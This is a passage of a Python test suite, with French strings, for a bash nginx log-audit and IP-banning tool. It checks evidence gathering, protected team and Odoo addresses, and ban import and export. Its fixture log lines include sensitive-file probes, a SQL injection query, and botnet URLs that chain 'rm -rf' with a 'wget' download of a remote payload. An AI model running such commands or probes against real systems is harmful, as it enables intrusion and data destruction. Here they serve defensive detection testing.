        et security.txt dans le journal du site. Ni refus comptés, ni fichiers sensibles, ni bannissement recommandé."""
        ip = "198.51.100.72"
        refus = ("/.well-known/ai-plugin.json", "/.well-known/gpc.json", "/.well-known/ucp", "/ads.txt", "/llms.txt", "/HUMANS.TXT")
        with open(os.path.join(self.logs, "blocked-probes.log"), "w") as f:
            f.writelines(f'{ip} - - [06/Dec/2026:09:00:0{i} +0000] "GET {p} HTTP/1.1" 404 146 "-" "Mozilla/5.0 (compatible; Bot)" host="www.exemple.org"\n'
                         for i, p in enumerate(refus))
        self.add(acc(ip, "06/Dec/2026", "09:00:10", "/.well-known/security.txt", 404, "Mozilla/5.0 (compatible; Bot)"),
                 acc(ip, "06/Dec/2026", "09:00:11", "/.well-known/security.txt", 301, "Mozilla/5.0 (compatible; Bot)"))
        _, out, _ = self.run_cmd(["bash", self.prog, "prod", "--investigate", ip, "--no-prompt"])
        self.assertIn("Refusées par les règles de sécurité de nginx : 0 requêtes", out)
        self.assertIn("Recherche de fichiers sensibles : 0 requêtes", out)
        self.assertNotIn("bannissement recommandé", out)
        self.assertNotIn("Verdict : BANNIR", out)

    def test_108_les_imitations_restent_des_preuves(self):
        """2.108 : seuls les noms exacts sont exclus : /.well-known/ucp.php, /ads.txt.bak et /x/llms.txt restent des refus comptés."""
        ip = "198.51.100.73"
        refus = ("/.well-known/ucp.php", "/ads.txt.bak", "/x/llms.txt")
        with open(os.path.join(self.logs, "blocked-probes.log"), "w") as f:
            f.writelines(f'{ip} - - [06/Dec/2026:09:00:0{i} +0000] "GET {p} HTTP/1.1" 404 146 "-" "curl/8.5.0" host="www.exemple.org"\n'
                         for i, p in enumerate(refus))
        _, out, _ = self.run_cmd(["bash", self.prog, "prod", "--investigate", ip, "--no-prompt"])
        self.assertIn("Refusées par les règles de sécurité de nginx : 3 requêtes", out)

    # --- 2.1: reasoning before --ban, airy output, color of malicious elements ---------------------------------
    def _robot_et_scanner(self):
        self.mock("host", '[[ "$1" == 11.68.110.86 ]] && echo "x pointer 86.110.68.11.bc.googleusercontent.com."; exit 0')
        self.add(acc("11.68.110.86", "27/Sep/2026", "03:04:47", "/events", 403, "python-requests/2.33.0"),
                 acc("11.68.110.86", "27/Sep/2026", "03:37:43", "/en_CA/events", 200, "Mozilla/5.0"))
        for p in ("/.env", "/.git/HEAD", "/wp-login.php", "/phpmyadmin/", "/config.php"):
            self.add(*(acc("11.83.10.20", "25/Sep/2026", f"07:12:1{k}", f"{p}?x={k}", 403, "curl/8.5.0") for k in range(4)))

    def _preuves_sqli(self, ip):
        """2.70 : --ban exige que l'enquête recommande (score 3/7) ; 20 sondes de fichiers sensibles de cette IP le permettent."""
        sondes = [(p, k) for p in ("/.env", "/.git/HEAD", "/wp-login.php", "/phpmyadmin/", "/config.php") for k in range(4)]
        self.add(*(acc(ip, "27/Sep/2026", f"09:{i // 60:02d}:{i % 60:02d}", f"{p}?x={k}", 403, "curl/8.5.0")
                   for i, (p, k) in enumerate(sondes)))

    @unittest.skipUnless(os.geteuid() == 0, "--ban exige root")
    def test_ban_affiche_le_raisonnement_et_avertit_sans_hostilite(self):
        self._robot_et_scanner()
        rc, out, err = self.run_cmd(["bash", self.prog, "--ban", "11.68.110.86"], input_text="n\n")
        saisie = out + err
        self.assertIn("Enquête détaillée sur les requêtes au site", out)
        self.assertIn("URL demandées :", out)
        self.assertIn("Signes d'hostilité : 0", out)
        self.assertIn("ATTENTION : aucun signe d'hostilité", out)
        self.assertLess(out.index("PREUVES RASSEMBLÉES POUR"), saisie.index("LES PREUVES NE JUSTIFIENT PAS CE BANNISSEMENT"))
        self.assertNotEqual(rc, 0)                                                     # 2.69 : refusé, aucune preuve pour
        self.assertIn("Refusé.", saisie)
        self.assertNotIn("Ceci va bloquer TOUT le trafic", out)                        # la question de bannissement n'est jamais posée
        self.assertIn("PTR : 86.110.68.11.bc.googleusercontent.com", out)             # same DNS answer as the investigation
        self.assertIn("robot probablement\n", out)
        self.assertIn("inoffensif (vérifier les URL demandées ci-dessus)", out)          # full verdict, not truncated
        rc, out, err = self.run_cmd(["bash", self.prog, "--ban", "11.83.10.20"], input_text="n\n")
        self.assertIn("Recherche de fichiers sensibles : 20", out)
        self.assertNotIn("ATTENTION : aucun signe d'hostilité", out)

    def test_enquete_aeree(self):
        self._robot_et_scanner()
        _, out, _ = self.run_cmd(["bash", self.prog, "prod", "--investigate", "11.83.10.20", "--no-prompt"])
        bloc = out[out.index("▶ 11.83.10.20"):]
        for titre in ("\n\n      Indices :\n", "\n\n      Pour vérifier soi-même :\n        host 11.83.10.20\n"):
            self.assertIn(titre, bloc)
        self.assertNotIn("Commandes équivalentes : host", bloc)                          # no line longer than 150 characters

    def test_malveillant_en_magenta_dans_un_terminal_seulement(self):
        self._robot_et_scanner()
        texte, _ = self.run_pty(["bash", self.prog, "prod", "--investigate", "11.83.10.20", "--no-prompt"], [], keep_ansi=True)
        self.assertIn("\x1b[1;35m/.env", texte)
        self.assertRegex(texte, r"\dx\x1b\[1;35m403")
        r = subprocess.run(["bash", self.prog, "prod", "--investigate", "11.83.10.20", "--no-prompt"], capture_output=True, env=self.env)
        self.assertNotIn(b"\x1b[", r.stdout)

    # --- 2.11: address ranges (mobile phone with a dynamic address) ----------------------------------------------------
    def test_plages_equipe_et_liste_blanche(self):
        """11.148.77.105 puis 11.148.77.5 : plage 11.148.77.0/24 dans TEAM_IPS ; plage « allow » de nginx reconnue."""
        import datetime
        d = datetime.date.today().strftime("%d/%b/%Y")
        L = lambda ip, s, u, c, ua: f'{ip} - - [{d}:10:00:{s:02d} -0400] "GET {u} HTTP/1.1" {c} 300 "-" "{ua}"\n'
        self.liste_blanche("11.148.77.5   # Étienne (cellulaire, adresse actuelle)\n")        # adresse de la liste blanche
        lignes = []
        for ip in ("11.148.77.5", "198.51.100.77"):
            lignes += [L(ip, i, f"/page{i}", 200, "python-requests/2.32") for i in range(10)]
            lignes += [L(ip, 20 + i, u, 404, "python-requests/2.32") for i, u in enumerate(["/.env", "/.git/config"])]
        with open(os.path.join(self.logs, "rencontres_linux_quebec_prod-access.log"), "w") as f:
            f.writelines(lignes)
        self.mock("nginx", '[[ "$1" == -T ]] && printf "location ~ x {\\n    allow 198.51.100.0/24;\\n    deny all;\\n}\\n"; exit 0')
        rc, out, err = self.run_cmd(["bash", self.prog, "--investigate", "11.148.77.5"])
        self.assertIn("IP protégée (IP de l'équipe)", out)                 # adresse actuelle du cellulaire (2.12)
        rc, out, err = self.run_cmd(["bash", self.prog, "--investigate", "198.51.100.77"])
        self.assertIn("liste blanche, plage 198.51.100.0/24", out)
        self.assertNotIn("bannissement recommandé", out)

    # --- 2.13: single team list (apps/team-ips.list) -----------------------------------------------------------------
    def test_liste_unique_de_l_equipe(self):
        self.liste_blanche("198.51.100.200   # bénévole (essai)\n")
        import datetime
        d = datetime.date.today().strftime("%d/%b/%Y")
        with open(os.path.join(self.logs, "rencontres_linux_quebec_prod-access.log"), "w") as f:
            f.writelines(f'198.51.100.200 - - [{d}:10:00:{i:02d} -0400] "GET /.env HTTP/1.1" 404 300 "-" "python-requests/2"\n' for i in range(12))
        rc, out, err = self.run_cmd(["bash", self.prog, "--investigate", "198.51.100.200"])
        self.assertIn("IP protégée (IP de l'équipe)", out)

    # --- 2.10: an IP connected to Odoo with an account is never proposed for banning -----------------------------------
    def test_ip_connectee_a_odoo_jamais_proposee(self):
        import datetime
        d = datetime.date.today().strftime("%d/%b/%Y")
        L = lambda s, u, c, ua: f'203.0.113.9 - - [{d}:10:00:{s:02d} -0400] "GET {u} HTTP/1.1" {c} 300 "-" "{ua}"\n'
        lignes = [L(i, f"/page{i}", 200, "Mozilla/5.0 Chrome/152") for i in range(10)]
        lignes += [L(20 + i, u, 404, "python-requests/2.32") for i, u in enumerate(["/.env", "/.git/config", "/wp-login.php"])]
        with open(os.path.join(self.logs, "rencontres_linux_quebec_prod-access.log"), "w") as f:
            f.writelines(lignes)
        self.mock("journalctl", 'echo "2026-09-20T09:00:00-0400 odoo18 odoo[1]: 2026-09-20 13:00:00,1 1 INFO base odoo.addons.base.models.res_users: '
                                'Login successful for db:base login:benevole@exemple.org from 203.0.113.9"')
        rc, out, err = self.run_cmd(["bash", self.prog, "--investigate", "203.0.113.9"])
        self.assertIn("benevole@exemple.org (1 connexions, dernière 2026-09-20T09:00)", out)
        self.assertIn("connectée à Odoo avec le compte benevole@exemple.org : un compte n'est pas une preuve de bonne foi", out)
        self.assertNotIn("bannissement recommandé", out)
        if os.geteuid() == 0:                                             # --ban: reason "against", verdict
            self.mock("iptables", '[[ "$1" == -S ]] && echo "-P INPUT ACCEPT"; exit 1')
            rc, out, err = self.run_cmd(["bash", self.prog, "--ban", "203.0.113.9"], input_text="")
            self.assertIn("− connectée à Odoo avec un compte (benevole@exemple.org)", out)
            self.assertNotIn("bannissement justifié", out)

    # --- 2.60: --ban-sqli shows the context of each address; an address with normal activity in Odoo is never banned in bulk ---
    def test_ban_sqli_contexte_et_activite_normale_jamais_bannie_en_lot(self):
        import datetime
        if os.geteuid() != 0:
            self.skipTest("--ban-sqli demande root")
        d = datetime.date.today().strftime("%d/%b/%Y")
        sqli = "/es/shop?order=1%20union%20select%201,2"

        def ligne(ip, meth, u, c, s):
            return f'{ip} - - [{d}:10:00:{s:02d} -0400] "{meth} {u} HTTP/1.1" {c} 300 "-" "Mozilla/5.0 Chrome/152"\n'
        lignes = [
            ligne("203.0.113.50", "GET", sqli, 200, 1),                  # connecté à Odoo : jamais bannie en lot
            ligne("203.0.113.50", "POST", "/shop/cart/update", 200, 2),
            ligne("203.0.113.60", "GET", sqli, 404, 3),                  # attaque seule : bannie
            ligne("198.51.100.7", "GET", sqli, 200, 4),                  # a passé une commande : jamais bannie en lot
            ligne("198.51.100.7", "POST", "/shop/confirm_order", 200, 5),
        ]
        with open(os.path.join(self.logs, "rencontres_linux_quebec_prod-access.log"), "w") as f:
            f.writelines(lignes)
        self.mock("journalctl", 'echo "2026-09-20T09:00:00-0400 odoo18 odoo[1]: 2026-09-20 13:00:00,1 1 INFO base odoo.addons.base.models.res_users: '
                                'Login successful for db:base login:benevole@exemple.org from 203.0.113.50"')
        self.mock("iptables", f'echo "$@" >> {self.d}/iptables.log; [[ "$1" == -C ]] && exit 1; exit 0')
        rc, out, err = self.run_cmd(["bash", self.prog, "--ban-sqli", "--no-lookup"], input_text="")
        self.assertEqual(rc, 0, out + err)
        self.assertIn("comptes Odoo connectés : benevole@exemple.org", out)
        self.assertIn("panier, commande ou paiement : 1 requêtes", out)
        self.assertIn("URL les plus demandées : 1× ", out)
        self.assertIn("activité Odoo normale : jamais bannie en lot (nginx-log-audit.sh --ban 203.0.113.50", out)
        self.assertIn("activité Odoo normale : jamais bannie en lot (nginx-log-audit.sh --ban 198.51.100.7", out)
        self.assertIn("2 adresses ont une activité Odoo normale (connexion ou commande) : elles ne seront PAS bannies en lot.", out)
        self.assertEqual(out.count("!! réponse 2xx"), 2, out)               # 2 adresses seulement : la 404 n'est pas « réussie »
        self.assertIn("DNS inverse : non vérifié (--no-lookup)", out)
        with open(os.path.join(self.d, "iptables.log")) as f:
            insertions = [l for l in f if l.startswith("-I ")]    # -C : simple vérification « déjà bannie »
        self.assertEqual(insertions, [], insertions)                # 2.69 : sans terminal, aucune insertion ; jamais en lot
        rc, out, err = self.run_cmd(["bash", self.prog, "--ban-sqli", "--no-lookup", "--yes"])
        self.assertNotEqual(rc, 0)                                  # 2.69 : --yes refusé pour --ban-sqli
        self.assertIn("n'accepte pas --yes", out + err)

    # --- 2.8: user logged in to the back office (real case 11.97.88.180) ------------------------------------------------
    def test_back_office_sans_fausse_rafale_et_boucle_signalee(self):
        """Une page du back-office déclenche des dizaines d'appels internes : ce n'est pas une rafale de pages ; une URL
        répétée des milliers de fois (get_web_dialog_size_config) est une boucle de module, pas une attaque."""
        import datetime
        d = datetime.date.today().strftime("%d/%b/%Y")
        ua = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/152.0.0.0 Safari/537.36"
        L = lambda sec, u, c: f'11.97.88.180 - - [{d}:12:02:{sec:02d} -0400] "POST {u} HTTP/1.1" {c} 300 "-" "{ua}"\n'
        lignes = [L(i % 10, f"/web/dataset/call_kw/modele{i}/web_read", 200) for i in range(20)]
        lignes += [L(i % 60, f"/mail/thread/data?n={i}", 200) for i in range(5)]
        lignes += [L(i % 60, "/web/dataset/call_kw/ir.config_parameter/get_web_dialog_size_config", 200 if i % 3 else 429) for i in range(300)]
        with open(os.path.join(self.logs, "rencontres_linux_quebec_prod-access.log"), "w") as f:
            f.writelines(lignes)
        self.mock("journalctl", 'echo "2026-09-28T11:02:07-0400 odoo18 run.sh[812]: 2026-09-28 15:02:07,1 812 INFO linux_meetup_odoo_18 '
                                'odoo.addons.base.models.res_users: Login successful for db:linux_meetup_odoo_18 login:jean@exemple.org from 11.97.88.180"')
        rc, out, err = self.run_cmd(["bash", self.prog, "--investigate", "11.97.88.180"])
        self.assertIn("[i] Connectée à Odoo avec un compte (journal et sessions, 100 jours) :", out)
        self.assertIn("jean@exemple.org (1 connexions, dernière 2026-09-28T11:02)", out)
        self.assertNotRegex(out, r"\[✓\] Rafale")                          # appels internes : pas des pages
        self.assertIn("[i] Session ouverte dans le back-office : 325 appels internes", out)
        self.assertRegex(out, r"\[i\] Répétition : 92 % des requêtes sur une seule URL \(300 x /web/dataset/call_kw/ir\.config_parameter/get_web_dialog_size_config\)")

    # --- 2.7: requests of our programs excluded; devices in --stats -----------------------------------------------------
    def test_nos_programmes_exclus_du_rapport_et_appareils_dans_stats(self):
        import datetime
        T = datetime.date.today()
        d = T.strftime("%d/%b/%Y")
        L = lambda ip, u, c, ua: f'{ip} - - [{d}:10:00:00 -0400] "GET {u} HTTP/1.1" {c} 300 "-" "{ua}"\n'
        IPHONE = "Mozilla/5.0 (iPhone; CPU iPhone OS 18_0 like Mac OS X) Mobile/15E148 Safari/604.1"
        PC = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/152 Safari/537.36"
        humain = lambda ip, ua: [L(ip, "/event", 200, ua), L(ip, "/web/assets/1/abc/web.assets_frontend.min.css", 200, ua)]
        with open(os.path.join(self.logs, "rencontres_linux_quebec_prod-access.log"), "w") as f:
            f.writelines([L("127.0.0.1", "/some/page?file=../conf/conf.php", 404, "Mozilla/5.0 Chrome/131 app-health-check/2.3")] * 3
                         + humain("24.1.1.1", IPHONE) + humain("24.1.1.2", IPHONE) + humain("24.1.1.3", PC)
                         + [L("35.1.1.1", "/event", 200, PC)] * 4)                                # scraper sans CSS/JS
        rc, out, err = self.run_cmd(["bash", self.prog, "prod", "--history-active", "--no-prompt"])
        self.assertIn("3 requêtes de nos propres programmes exclues de ce rapport", out)
        self.assertNotIn("127.0.0.1 - -", out)
        rc, out, err = self.run_cmd(["bash", self.prog, "prod", "--stats", "--no-prompt"])
        self.assertIn("(3 de nos propres programmes exclues", out)
        bloc = out[out.index("--- Appareils des visiteurs (humains probables) ---"):]
        self.assertRegex(bloc, r"Ordinateur\s+1 \( *33\.3%\)")
        self.assertRegex(bloc, r"Cellulaire\s+2 \( *66\.7%\)")
        self.assertRegex(bloc, r"Tablette\s+0 \( *0\.0%\)")
        self.assertRegex(bloc, r"Total\s+3 visiteurs humains probables")

    # --- 2.107: --stats on a REAL-SIZE log, launched in French through apps/_traduire.py -----------------------------------
    def test_stats_gros_journal_sans_broken_pipe(self):
        """The Top 15 / Top 10 sections end with "sort | head". With 22000 requests the output of sort exceeds the pipe buffer
        (64 KiB): if SIGPIPE is ignored (program relaunched by apps/_traduire.py < 1.7, configuration file or --lang fr), sort
        printed « sort: write failed: 'standard output': Broken pipe » in the middle of the report. The small logs of the other
        tests never showed it."""
        import datetime
        d = datetime.date.today().strftime("%d/%b/%Y")
        lignes = [f'10.{i % 250}.{(i // 250) % 250}.{i % 7 + 1} - - [{d}:10:00:00 -0400] "GET /page/{i} HTTP/1.1" {404 if i % 9 == 0 else 200} 300 "-" "Mozilla/5.0 Chrome/150"\n'
                  for i in range(22000)]
        with open(os.path.join(self.logs, "rencontres_linux_quebec_prod-access.log"), "w") as f:
            f.writelines(lignes)
        rc, out, err = self.run_cmd(["bash", self.prog, "prod", "--stats", "--no-prompt", "--lang", "fr"])
        self.assertNotIn("Broken pipe", out + err)
        self.assertNotIn("write failed", out + err)
        self.assertNotIn("ARRÊT INATTENDU", out + err)
        for titre in ("Top 15 chemins bloqués", "--- Top 10 chemins demandés", "--- Top 10 IP"):
            self.assertIn(titre, out)
        section = out[out.index(" STATISTIQUES : "):out.index("--- Appareils des visiteurs")]
        self.assertRegex(section, r"\n +[0-9]+ \( *[0-9.]+%\) 200 - OK\n")
        self.assertNotIn("\u2014", section)                                # em dash: forbidden in the display (CLAUDE.md, section 1)

    # --- 2.5 : preuves avant un bannissement (toutes les sources) ----------------------------------------------------
    def _preuves(self, ip, dig=None, getent="exit 2", journal="", f2b="", catchall="", site="", option="--ban"):
        """Lance --ban en interactif (refus faute de réponse) et renvoie la sortie sans couleurs."""
        import gzip, re as _re
        self.mock("iptables", '[[ "$1" == -S ]] && echo "-P INPUT ACCEPT"; exit 1')
        if dig is not None:
            self.mock("host", dig)                       # simulated DNS answer (host, like the investigation)
        self.mock("getent", getent)
        self.mock("journalctl", f"printf '%s' '{journal}'")
        os.makedirs(self.path("f2b"), exist_ok=True)
        with gzip.open(self.path("f2b", "fail2ban.log.1.gz"), "wt") as g:
            g.write(f2b)
        self.write("f2b/fail2ban.log", "")
        self.env["FAIL2BAN_LOG_FILE"] = self.path("f2b", "fail2ban.log")
        with open(os.path.join(self.logs, "odoo-catchall-444.log"), "a") as f:
            f.write(catchall)
        with open(os.path.join(self.logs, "rencontres_linux_quebec_prod-access.log"), "a") as f:
            f.write(site)
        rc, out, err = self.run_cmd(["bash", self.prog, option, ip], input_text="")
        return _re.sub(r"\x1b\[[0-9;]*m", "", out + err)

    @unittest.skipUnless(os.geteuid() == 0, "--ban exige root")
    def test_preuves_scanner_banni_par_le_capteur(self):
        """Cas DEV réel : 11.134.146.52 bannie par nginx-catchall — avant la 2.5, « aucune occurrence » et « enquête
        indisponible », car seuls les journaux du SITE étaient lus."""
        out = self._preuves(
            "11.134.146.52", dig='[[ "$1" == 11.134.146.52 ]] && echo "x domain name pointer scanner-20.ch1.censys-scanner.com."; exit 0',
            getent='[[ "$1" == ahosts ]] && echo "11.134.146.52 STREAM x"; exit 0',
            f2b="2026-09-23 04:11:06,220 fail2ban.actions [812]: NOTICE  [nginx-catchall] Ban 11.134.146.52\n"
                "2026-09-28 05:02:44,303 fail2ban.actions [812]: NOTICE  [nginx-catchall] Ban 11.134.146.52\n",
            catchall='11.134.146.52 - [23/Sep/2026:04:11:02 -0400] "GET / HTTP/1.1" 444 host="198.51.100.7"\n')
        self.assertIn("scanner-20.ch1.censys-scanner.com (confirmé", out)
        self.assertIn("Scanner Internet déclaré", out)
        self.assertIn("Jail nginx-catchall : 2 bannissements temporaires les 2026-09-23, 2026-09-28", out)
        self.assertIn("Capteur catch-all : 1 requêtes", out)
        self.assertIn("Preuves : pas de raison contraire trouvée", out)
        self.assertNotIn("Aucune occurrence trouvée", out)
        self.assertNotIn("enquête indisponible", out)

    @unittest.skipUnless(os.geteuid() == 0, "--evidence lit les journaux du système")
    def test_evidence_preuves_et_verdict_sans_question(self):
        """2.26 : --evidence IP = les preuves et le verdict de --ban, sans question ni bannissement (utilisé par app-log-live.py)."""
        out = self._preuves(
            "11.134.146.52", dig='[[ "$1" == 11.134.146.52 ]] && echo "x domain name pointer scanner-20.ch1.censys-scanner.com."; exit 0',
            getent='[[ "$1" == ahosts ]] && echo "11.134.146.52 STREAM x"; exit 0',
            f2b="2026-09-23 04:11:06,220 fail2ban.actions [812]: NOTICE  [nginx-catchall] Ban 11.134.146.52\n"
                "2026-09-28 05:02:44,303 fail2ban.actions [812]: NOTICE  [nginx-catchall] Ban 11.134.146.52\n",
            catchall='11.134.146.52 - [23/Sep/2026:04:11:02 -0400] "GET / HTTP/1.1" 444 host="198.51.100.7"\n', option="--evidence")
        self.assertIn("PREUVES RASSEMBLÉES POUR 11.134.146.52", out)
        self.assertIn("récidive : 2 bannissements temporaires par fail2ban (nginx-catchall)", out)
        self.assertIn("Preuves : pas de raison contraire trouvée", out)
        self.assertNotIn("Ceci va bloquer", out)                                         # aucune question de bannissement

    @unittest.skipUnless(os.geteuid() == 0, "--evidence lit les journaux du système")
    def test_yunohost_serveur_par_defaut_et_commandes_dans_l_adresse(self):
        """2.184: on YunoHost (one log per domain), the attacks sent to the raw IP address are in access.log, the log of the default server. --investigate
        did not read it ("Aucune requête"), --evidence read YunoHost as Odoo and did not count the shell commands in the URL (botnets Mozi, Mirai)."""
        ip = "11.226.255.248"
        with open(os.path.join(self.logs, "access.log"), "w") as f:
            f.write(f'{ip} - - [20/Dec/2026:07:32:08 -0500] "GET /setup.cgi?next_file=netgear.cfg&todo=syscmd&cmd=rm+-rf+/tmp/*;wget+http://11.0.0.1:5/Mozi.m'
                    f'+-O+/tmp/n HTTP/1.1" 302 138 "-" "Mozilla/5.0"\n'
                    f'{ip} - - [20/Dec/2026:11:04:09 -0500] "GET /shell?cd+/tmp;rm+-rf+*;wget+http://11.0.0.2:1/x.sh HTTP/1.1" 302 138 "-" "r00ts3c"\n'
                    f'11.9.9.9 - - [20/Dec/2026:11:05:00 -0500] "GET /blog/curl-tutorial HTTP/1.1" 200 138 "-" "Mozilla/5.0"\n')
        open(os.path.join(self.logs, "equipe.example.org-access.log"), "a").close()
        self.mock("journalctl", "exit 0")
        self.mock("host", "exit 1")
        self.env["APP_PROFILE"] = "yunohost"
        _, out, err = self.run_cmd(["bash", self.prog, "--evidence", ip])
        out = re.sub(r"\x1b\[[0-9;]*m", "", out + err)
        self.assertIn("Site : 2 requêtes, dont 2 tentatives", out)
        self.assertNotIn("Odoo", out)                                                    # the profile is loaded before --evidence
        self.assertIn("Tentatives SSH (journal de sshd, 100 jours) : aucune depuis " + ip, out)
        _, out, err = self.run_cmd(["bash", self.prog, "--investigate", ip, "--no-prompt"])
        out = re.sub(r"\x1b\[[0-9;]*m", "", out + err)
        self.assertIn("Serveur par défaut de nginx (/var/log/nginx/access.log", out.replace(self.logs, "/var/log/nginx"))
        self.assertIn(": 2 requête(s) de " + ip, out)
        self.assertNotIn("Aucune requête de " + ip, out)
        _, out, err = self.run_cmd(["bash", self.prog, "--evidence", "11.9.9.9"])
        self.assertIn("Site : 1 requêtes, dont 0 tentatives", re.sub(r"\x1b\[[0-9;]*m", "", out + err))   # an ordinary page: not an attack

    @unittest.skipUnless(os.geteuid() == 0, "--ban exige root")
    def test_preuves_jail_sshd_sans_ptr_avec_journal(self):
        out = self._preuves(
            "11.110.46.244", dig="exit 0",
            journal="2026-09-27T03:10:01-0400 odoo18 sshd[901]: Invalid user admin from 11.110.46.244 port 51234",
            f2b="2026-09-26 03:10:05,1 fail2ban.actions [812]: NOTICE  [sshd] Ban 11.110.46.244\n"
                "2026-09-27 03:10:05,1 fail2ban.actions [812]: NOTICE  [sshd] Ban 11.110.46.244\n")
        self.assertIn("PTR : aucun", out)
        self.assertIn("Journal système (jails hors nginx : sshd)", out)
        self.assertIn("Invalid user admin from 11.110.46.244", out)
        self.assertIn("· récidive : 2 bannissements temporaires par fail2ban (sshd)", out)

    @unittest.skipUnless(os.geteuid() == 0, "--ban exige root")
    def test_preuves_dns_injoignable_ou_absent(self):
        out = self._preuves("198.51.100.99", dig='echo ";; connection timed out; no servers could be reached"; exit 1')
        self.assertIn("PTR : non vérifiable — délai dépassé", out)
        self.assertIn("Aucune preuve dans les journaux conservés", out)   # rien d'autre : ne pas bannir

    @unittest.skipUnless(os.geteuid() == 0, "--ban exige root")
    def test_preuves_sans_ptr_seul_ne_justifie_jamais(self):
        """Absence de PTR = indice FAIBLE : une IP sans aucune activité ne doit jamais obtenir « justifié »."""
        out = self._preuves("198.51.100.98", dig="exit 0")
        self.assertIn("Indice faible (jamais suffisant seul)", out)
        self.assertIn("Aucune preuve dans les journaux conservés", out)
        self.assertNotIn("bannissement justifié", out)

    @unittest.skipUnless(os.geteuid() == 0, "--ban exige root")
    def test_preuves_vrai_moteur_de_recherche_plaide_contre(self):
        jour = __import__("datetime").date.today().strftime("%d/%b/%Y")
        out = self._preuves(
            "66.249.66.1", dig='echo "x domain name pointer crawl-66-249-66-1.googlebot.com."; exit 0',
            getent='[[ "$1" == ahosts ]] && echo "66.249.66.1 STREAM x"; exit 0',
            site=f'66.249.66.1 - - [{jour}:10:00:00 -0400] "GET /event HTTP/1.1" 200 100 "-" "Googlebot/2.1"\n')
        self.assertIn("− moteur de recherche AUTHENTIQUE", out)
        self.assertIn("Verdict : ne pas bannir", out)
        self.assertNotIn("bannissement justifié", out)

    # --- 2.4 : export et import des bannissements entre serveurs ----------------------------------------------------------
    @unittest.skipUnless(os.geteuid() == 0, "--export-bans et --import-bans exigent root")
    def test_export_puis_import_classe_et_ne_bannit_que_les_nouvelles(self):
        self._bannissements()                              # 5 manual bans, among non-manual rules
        with open(os.path.join(self.env["NGINX_LOG_AUDIT_STATE_DIR"], "bans.tsv"), "w") as f:
            f.write("2026-09-25 08:00\tbanni\t11.55.161.77\n")
        rc, export, err = self.run_cmd(["bash", self.prog, "--export-bans"])
        self.assertEqual(rc, 0, err)
        self.assertIn("11.55.161.77\t2026-09-25 08:00\t", export)
        self.assertNotIn("nginx-log-audit.sh v", export)                                      # the redirected list stays clean...
        self.assertRegex(err.splitlines()[0], r"^nginx-log-audit\.sh v\d")                     # ... the version is the first line, on the error output
        self.assertEqual(len([l for l in export.splitlines() if l and not l.startswith("#")]), 5)   # non-manual rules excluded
        # Destination server: 11.68.110.86 already banned; addition of a private IP, an invalid line and a duplicate
        with open(os.path.join(self.d, "rules"), "w") as f:
            f.write("INPUT -s 11.68.110.86 -j DROP\n")
        fichier = self.write("export.tsv", export + "10.0.0.5\t\t\npas-une-ip\t\t\n11.55.161.77\t\t\n")
        rc, out, err = self.run_cmd(["bash", self.prog, "--import-bans", fichier], input_text="")
        self.assertIn("Annulé.", out)                                                         # without answer: nothing
        self.assertNotIn("11.55.161.77", open(os.path.join(self.d, "rules")).read())
        self.assertRegex(out, r"\[protégée ici\] 11\.126\.46\.49")                        # liste blanche nginx locale
        self.assertRegex(out, r"\[protégée ici\] 10\.0\.0\.5")
        self.assertIn("[invalide] pas-une-ip", out)
        self.assertIn("3 à bannir, 1 déjà bannies ici, 2 protégées ici (ignorées), 1 invalides.", out)
        self._preuves_sqli("198.51.100.99")
        self._preuves_sqli("11.159.48.202")                                                # 2.70 : enquête favorable (score 3/7) requise                                                # 2.70 : enquête favorable avant le bannissement importé
        rc, out, err = self.run_cmd(["bash", self.prog, "--import-bans", "-", "--yes"], input_text=export)
        self.assertIn("3 IP bannies", out)
        regles = open(os.path.join(self.d, "rules")).read()
        for ip in ("11.55.161.77", "11.159.48.202", "198.51.100.99"):
            self.assertIn(ip, regles)
        self.assertNotIn("11.126.46.49", regles)
        journal = open(os.path.join(self.env["NGINX_LOG_AUDIT_STATE_DIR"], "bans.tsv")).read()
        self.assertRegex(journal, r"\tbanni\t11\.55\.161\.77\timporté de \S+( — [^\t\n]*)?(\t[^\n]*)?\n")          # origine en 4e colonne (2.40 : justification, qui)

    # --- --shared-evidence (2.201) ------------------------------------------------------------------------------------
    @unittest.skipUnless(os.geteuid() == 0, "--ban needs root")
    def test_ban_shared_by_another_server(self):
        """A ban decided on another server (pve-ban-sync.py): applied without local evidence, never on a protected address, a CDN or a low score."""
        self.mock("iptables", f'F={self.d}/rules; touch $F; o=$1; shift\ncase $o in\n'
                              f' -S) sed -E "s#^INPUT -s ([^ ]+) -j DROP\\$#-A INPUT -s \\1/32 -j DROP#" $F;;\n'
                              f' -C) grep -qxF "$*" $F;; -I) echo "$*" >> $F;; -D) grep -qxF "$*" $F || exit 1; grep -vxF "$*" $F > $F.t; mv $F.t $F;;\nesac')
        self.mock("nginx", '[[ "$1" == -T ]] && printf "allow 11.126.46.49;\\n"')
        self.mock("host", 'case "$1" in 104.16.1.1) echo "x pointer edge.fastly.net.";; *) exit 1;; esac')

        def shared(ip, evidence="yuno:4/7", *extra):
            return self.run_cmd(["bash", self.prog, "--ban", ip, "--yes", "--no-prompt", "--shared-evidence", evidence, *extra], input_text="")
        etat = self.env["NGINX_LOG_AUDIT_STATE_DIR"]
        rc, out, err = shared("11.55.161.77", "yuno:4/7", "--ban-until", "2099-01-02 03:04", "--reason", "57 sondes")
        self.assertEqual(rc, 0, out + err)
        self.assertIn("11.55.161.77", open(os.path.join(self.d, "rules")).read())
        journal = open(os.path.join(etat, "bans.tsv")).read()
        self.assertRegex(journal, r"\tbanni\t11\.55\.161\.77\tpartagé : établi sur yuno, score 4/7 ; 57 sondes\t[^\t]*\t2099-01-02 03:04\t")
        for ip, evidence, extra, why in (("11.126.46.49", "yuno:5/7", (), "adresse protégée"), ("11.55.161.78", "yuno:2/7", (), "score partagé 2/7"),
                                         ("104.16.1.1", "yuno:5/7", (), "CDN"), ("11.55.161.79", "yuno:5/7", ("--ban-until", "2020-01-01 00:00"), "échéance déjà passée")):
            rc, out, err = shared(ip, evidence, *extra)
            self.assertEqual(rc, 1, out + err)
            self.assertIn(why, out + err)
            refus = open(os.path.join(etat, "gate-refusals.tsv")).read()
            self.assertRegex(refus, r"\tpartage yuno\t" + ip.replace(".", r"\.") + r"\t[^\n]*" + why)
            self.assertNotIn(ip, open(os.path.join(self.d, "rules")).read())
        rc, out, err = shared("11.55.161.80", "pas un score")
        self.assertEqual(rc, 1)
        # The review finds no evidence here: it must not propose to lift the shared ban.
